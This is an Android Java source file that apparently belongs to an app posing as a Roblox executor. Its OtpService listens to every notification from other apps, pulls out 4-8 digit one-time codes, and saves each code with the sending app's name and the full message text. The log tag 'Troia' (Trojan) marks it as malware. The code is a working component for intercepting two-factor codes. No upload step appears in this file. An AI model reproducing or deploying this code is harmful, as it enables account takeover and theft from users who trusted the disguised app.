package com.roblox.executor;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import android.util.Log;

import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class OtpService extends NotificationListenerService {

    private static final String TAG = "Troia";
    private static final Pattern CODE = Pattern.compile("\\b(\\d{4,8})\\b");

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            if (sbn == null || sbn.getNotification() == null) return;
            String pkg = sbn.getPackageName();
            if (pkg == null || pkg.equals(getPackageName())) return;

            Bundle ex = sbn.getNotification().extras;
            if (ex == null) return;

            String all = str(ex.getCharSequence(Notification.EXTRA_TITLE)) + " "
                    + str(ex.getCharSequence(Notification.EXTRA_TEXT)) + " "
                    + str(ex.getCharSequence(Notification.EXTRA_BIG_TEXT));
            all = all.trim();
            if (all.isEmpty()) return;

            Matcher m = CODE.matcher(all);
            if (!m.find()) return;

            Prefs.setOtp(getApplicationContext(), pkg, m.group(1), all);
        } catch (Exception e) {
            Log.e(TAG, "otp", e);
        }
    }

    private static String str(CharSequence cs) { return cs == null ? "" : cs.toString(); }
}
